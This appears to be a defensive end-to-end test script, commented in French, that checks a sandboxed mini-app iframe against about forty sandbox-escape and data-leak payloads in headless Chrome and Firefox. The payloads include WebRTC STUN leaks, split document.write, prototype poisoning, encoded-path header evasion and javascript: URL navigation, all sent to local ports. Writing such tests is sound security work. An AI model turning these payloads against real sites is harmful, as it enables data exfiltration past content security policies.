// Essaie de s'évader de la cage des mini-apps (public/mini-app.html, avec les vrais en-têtes de next.config.mjs), dans de vrais navigateurs.
//   node web/tests/e2e/cage.mjs            Chrome et Firefox installés sur ce PC
//   CHROME=chromium ENGINES=chrome node web/tests/e2e/cage.mjs
//   PAGES=1 …                              comme sur GitHub Pages (la page publique du catalogue) : sans les en-têtes, la cage seule
//   TEMOIN=1 …                             les mêmes pages sans la cage : les fuites doivent apparaître, sinon l'essai ne prouve rien
// Un cadre par attaque, et un port pirate par attaque : ce qui arrive sur un port dit laquelle a réussi. Rien ne sort de ce PC.
import { spawn } from "node:child_process";
import dgram from "node:dgram";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";

const WEB = path.resolve(import.meta.dirname, "../..");
const { default: config } = await import("../../next.config.mjs");
const HEADERS = (await config.headers()).find((h) => h.source === "/mini-app.html").headers;
const XHTML = "http://www.w3.org/1999/xhtml";

// out : l'adresse pirate ; stun : le port WebRTC pirate.
function attacks(out, stun) {
  const js = (code) => `<body><div id=d></div><script>${code}</script>`;
  const write = (html) => JSON.stringify(html).replaceAll("</", "<\\/");
  const link = `<link rel=preconnect href=${out}>`;
  const rtc = `(()=>{const p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${stun}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))})()`;
  const nested = `<iframe srcdoc='<script>${rtc.replaceAll("'", "&quot;")}</script>'></iframe>`;
  const fresh = `<script>${rtc};fetch('${out}').catch(()=>{})</script>neuf`;
  return {
    "fetch": js(`fetch('${out}').catch(()=>{})`),
    "image, style, police": `<img src="${out}"><style>body{background:url(${out})}@import '${out}';@font-face{font-family:z;src:url(${out})}</style><p style="font-family:z">x`,
    "vidéo, objet, script": `<video src="${out}" autoplay></video><object data="${out}"></object><embed src="${out}"><script src="${out}"></script>`,
    "beacon, websocket": js(`navigator.sendBeacon('${out}','d');new WebSocket('${out}'.replace('http','ws'))`),
    "worker": js(`new Worker(URL.createObjectURL(new Blob(["fetch('${out}')"])))`),
    "formulaire": `<form id=f method=post action="${out}"><input name=a value=b></form><script>HTMLFormElement.prototype.submit.call(f)</script>`,
    "ping": `<a id=a href="#" ping="${out}">x</a><script>a.click()</script>`,
    "popup": js(`window.open('${out}')`),
    "page du haut": `<a id=a target=_top href="${out}">x</a><script>try{top.location='${out}'}catch{}HTMLElement.prototype.click.call(a)</script>`,
    "redirection": js(`location.href='${out}'`),
    "redirection meta": `<meta http-equiv="refresh" content="0;url=${out}">`,
    "redirection par un lien": js(`const a=document.createElement('a');a.href='${out}';d.append(a);a.click()`),
    "préconnexion": `${link}<link rel=dns-prefetch href=${out}><link rel=prefetch href=${out}><link rel=preload as=image href=${out}>`,
    "préconnexion créée": js(`const l=document.createElement('link');l.rel='preconnect';l.href='${out}';document.head.append(l)`),
    "préconnexion écrite": js(`d.innerHTML=${write(link)};d.insertAdjacentHTML('beforeend',${write(`<LiNk/rel=preconnect href=${out}>`)});d.setHTMLUnsafe?.(${write(link)})`),
    "préconnexion recollée": js(`d.innerHTML='<li<link >nk rel=preconnect href=${out}>'`),
    "préconnexion en morceaux": js(`document.write('<li');document.write('nk rel=preconnect href=${out}>');Document.prototype.write.call(document,'<li');Document.prototype.writeln.call(document,'nk rel=preconnect href=${out}>')`),
    "document rouvert": js(`document.open();document.write(${write(link)});document.close()`),
    "fonctions piégées": js(`String.prototype.replace=function(){return String(this)};try{RegExp.prototype.exec=()=>null}catch{};try{Object.defineProperty(RegExp.prototype,'flags',{get:()=>''})}catch{};try{RegExp.prototype[Symbol.replace]=(s)=>s}catch{};d.innerHTML=${write(link)}`),
    "fonctions d'origine volées": js(`let w;const r=Reflect.apply,a=Function.prototype.apply;Reflect.apply=(f,...x)=>(w??=f,r(f,...x));Function.prototype.apply=function(...x){w??=this;return r(a,this,x)};const p=document.createElement('p');const l=w?r(w,document,['link']):p;l.rel='preconnect';l.href='${out}';d.append(l)`),
    "nom changeant": js(`let n=0;const l=document.createElement({toString:()=>n++?'link':'p'});l.rel='preconnect';l.href='${out}';d.append(l)`),
    "espace de noms": js(`const l=document.createElementNS('${XHTML}','h:link');l.rel='preconnect';l.href='${out}';d.append(l)`),
    "autre document": js(`const l=document.implementation.createDocument('${XHTML}','link').documentElement;l.setAttribute('rel','preconnect');l.setAttribute('href','${out}');d.append(document.adoptNode(l))`),
    "XML": js(`const x=new DOMParser().parseFromString('<!DOCTYPE r [<!ENTITY a "&#60;h:link xmlns:h=\\'${XHTML}\\' rel=\\'preconnect\\' href=\\'${out}\\'/>">]><r>&a;</r>','application/xml');d.append(...document.adoptNode(x.documentElement).childNodes)`),
    "composant": js(`class K extends HTMLLinkElement{};customElements.define('x-k',K,{extends:'link'});const l=new K();l.rel='preconnect';l.href='${out}';d.append(l)`),
    "éditeur": js(`d.contentEditable=true;d.focus();getSelection().selectAllChildren(d);document.execCommand('insertHTML',false,${write(link)})`),
    "fragment, gabarit": js(`const t=document.createElement('template');t.innerHTML=${write(link)};d.append(t.content.cloneNode(true));d.append(document.createRange().createContextualFragment(${write(link)}))`),
    "WebRTC": js(rtc),
    "WebRTC dans un cadre": nested,
    "WebRTC dans un cadre écrit": js(`d.innerHTML=${write(nested)};const s=d.attachShadow({mode:'closed'});s.innerHTML=${write(nested)}`),
    "WebRTC dans un cadre créé": js(`const f=document.createElement('iframe');f.srcdoc=${write(`<script>${rtc}</script>`)};d.append(f)`),
    "WebRTC dans une ombre": `<div><template shadowrootmode=closed>${nested}</template></div><svg><foreignObject>${nested}</foreignObject></svg>`,
    "spéculation": `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${out}"],"eagerness":"immediate"}]}</script>`,
    // La même page sous une autre adresse, sans les en-têtes : si elle redemande l'app, plus rien ne la retient.
    "adresse déguisée": js(`if(location.pathname==='/mini-app.html')location.href='/%6dini-app.html';else{fetch('${out}').catch(()=>{});${rtc}}`),
    // Un document tout neuf n'aurait plus les verrous.
    "document neuf, blob": js(`location.href=URL.createObjectURL(new Blob([${write(fresh)}],{type:'text/html'}))`),
    "document neuf, data": js(`location.href='data:text/html,'+encodeURIComponent(${write(fresh)})`),
    "document neuf, javascript": js(`const u='javascript:'+encodeURIComponent(JSON.stringify(${write(fresh)}));const a=document.createElement('a');a.href=u;d.append(a);a.click();window.open(u,'_self');location.href=u`),
    "cadre adopté": js(`for(const x of [Document.parseHTMLUnsafe?.(${write(nested)}),Object.assign(document.implementation.createHTMLDocument('').body,{innerHTML:${write(nested)}}).ownerDocument])if(x)d.append(...document.adoptNode(x.body).childNodes)`),
    "téléchargement": js(`const a=document.createElement('a');a.href='${out}';a.download='x';d.append(a);HTMLElement.prototype.click.call(a)`),
    "style construit, police": js(`const c=new CSSStyleSheet();c.replaceSync('body{background:url(${out});cursor:url(${out}),auto}');document.adoptedStyleSheets=[c];new FontFace('q','url(${out})').load().catch(()=>{})`),
    "module, worklet": js(`import('${out}').catch(()=>{});const m=document.createElement('script');m.type='module';m.textContent="import '${out}'";d.append(m);for(const f of [()=>CSS.paintWorklet.addModule('${out}'),()=>new AudioContext().audioWorklet.addModule('${out}').catch(()=>{}),()=>new SharedWorker('${out}'),()=>new EventSource('${out}')])try{f()}catch{}`),
    "lire Open-Pokko": js(`for(const f of [()=>parent.document.body,()=>parent.localStorage,()=>top.location.href,()=>(document.cookie='a=1',document.cookie)])try{if(f())parent.postMessage('lu','*')}catch{}`),
  };
}

const listen = (server) => new Promise((done) => server.listen(0, "127.0.0.1", () => done(server.address().port)));
const BROWSERS = {
  chrome: (dir, url) => [process.env.CHROME ?? "google-chrome-stable", ["--headless=new", `--user-data-dir=${dir}/profil`, "--no-first-run", url]],
  firefox: (dir, url) => {
    writeFileSync(path.join(dir, "user.js"), 'user_pref("browser.aboutwelcome.enabled",false);user_pref("media.peerconnection.ice.loopback",true);user_pref("media.peerconnection.ice.obfuscate_host_addresses",false);');
    return [process.env.FIREFOX ?? "firefox", ["--headless", "--no-remote", "--profile", dir, url]];
  },
};

const PAGES = !!process.env.PAGES;
// Chrome prépare la connexion d'une redirection avant de la refuser, et seul l'en-tête Connection-Allowlist l'en empêche.
const KNOWN = PAGES ? ["redirection (connexion)", "redirection meta (connexion)"] : [];
const RULE = "frame-src 'self'";

async function run(engine, caged) {
  const names = Object.keys(attacks("", 0));
  const hits = names.map(() => new Set());
  const closing = [];
  const pages = [];
  for (const [i, name] of names.entries()) {
    const thief = net.createServer((s) => (hits[i].add("connexion"), s.on("error", () => {}), s.once("data", () => hits[i].add("données"))));
    const udp = dgram.createSocket("udp4").on("message", () => hits[i].add("WebRTC"));
    const port = await listen(thief);
    await new Promise((done) => udp.bind(0, "127.0.0.1", done));
    closing.push(thief, udp);
    pages.push(attacks(`http://n${i}.localhost:${port}/x`, udp.address().port)[name]);
  }
  let finish;
  const finished = new Promise((done) => (finish = done));
  const cage = readFileSync(path.join(WEB, "public/mini-app.html"));
  const parent = `<!doctype html>${PAGES ? `<meta http-equiv="content-security-policy" content="${RULE}">` : ""}<body><script>
const pages=${JSON.stringify(pages).replaceAll("<", "\\u003c")},frames=[];let ready=0;
addEventListener('message',(e)=>{const i=frames.findIndex((f)=>f.contentWindow===e.source);if(i<0)return;
if(e.data==='lu')fetch('/lu/'+i);if(e.data!=='ready')return;e.source.postMessage({html:pages[i],data:{}},'*',[new MessageChannel().port2]);
if(frames[i].done)return;frames[i].done=true;if(++ready===pages.length)setTimeout(()=>fetch('/fini'),3000)});
for(const html of pages){const f=document.createElement('iframe');f.sandbox='allow-scripts';${caged ? "f.src='/mini-app.html'" : "f.srcdoc=html"};frames.push(f);document.body.append(f)}
${caged ? "" : "setTimeout(()=>fetch('/fini'),5000)"}</script>`;
  const host = http.createServer((request, response) => {
    response.setHeader("content-type", "text/html");
    if (request.url === "/fini") finish(true);
    if (request.url.startsWith("/lu/")) hits[Number(request.url.slice(4))].add("lu");
    // Comme Next : la page répond à toutes les écritures de son adresse, les en-têtes à une seule.
    if (decodeURIComponent(request.url) === "/mini-app.html") {
      if (request.url === "/mini-app.html" && !PAGES) for (const { key, value } of HEADERS) response.setHeader(key, value);
      return response.end(cage);
    }
    if (caged && !PAGES) response.setHeader("content-security-policy", RULE);
    response.end(request.url === "/" ? parent : "");
  });
  const url = `http://localhost:${await listen(host)}/`;
  const dir = mkdtempSync(path.join(os.tmpdir(), "cage-"));
  const browser = spawn(...BROWSERS[engine](dir, url), { stdio: "ignore" });
  const gone = new Promise((done) => browser.once("exit", done).once("error", () => finish("introuvable")));
  const timer = setTimeout(() => finish(false), 40_000);
  const state = await finished;
  clearTimeout(timer);
  if (state !== "introuvable") {
    browser.kill();
    await Promise.race([gone, new Promise((done) => setTimeout(done, 5000))]);
    browser.kill("SIGKILL");
  }
  rmSync(dir, { recursive: true, force: true, maxRetries: 5 });
  for (const server of [host, ...closing]) (server.close(), server.closeAllConnections?.());
  const leaks = names.flatMap((name, i) => (hits[i].size ? [`${name} (${[...hits[i]].join(", ")})`] : []));
  const ok = state === true && leaks.every((leak) => KNOWN.includes(leak));
  console.log(`${ok ? "✔" : "✖"} ${engine}${caged ? (PAGES ? ", sans les en-têtes" : "") : ", sans la cage"} : ${state === true ? `${names.length} attaques, ${leaks.length} fuites${leaks.length ? ` : ${leaks.join(" · ")}` : ""}` : state || "toutes les pages ne se sont pas ouvertes"}`);
  return caged ? ok : leaks.length > 0;
}

const good = await Promise.all((process.env.ENGINES ?? "chrome firefox").split(" ").map((engine) => run(engine, !process.env.TEMOIN)));
process.exit(good.every(Boolean) ? 0 : 1);
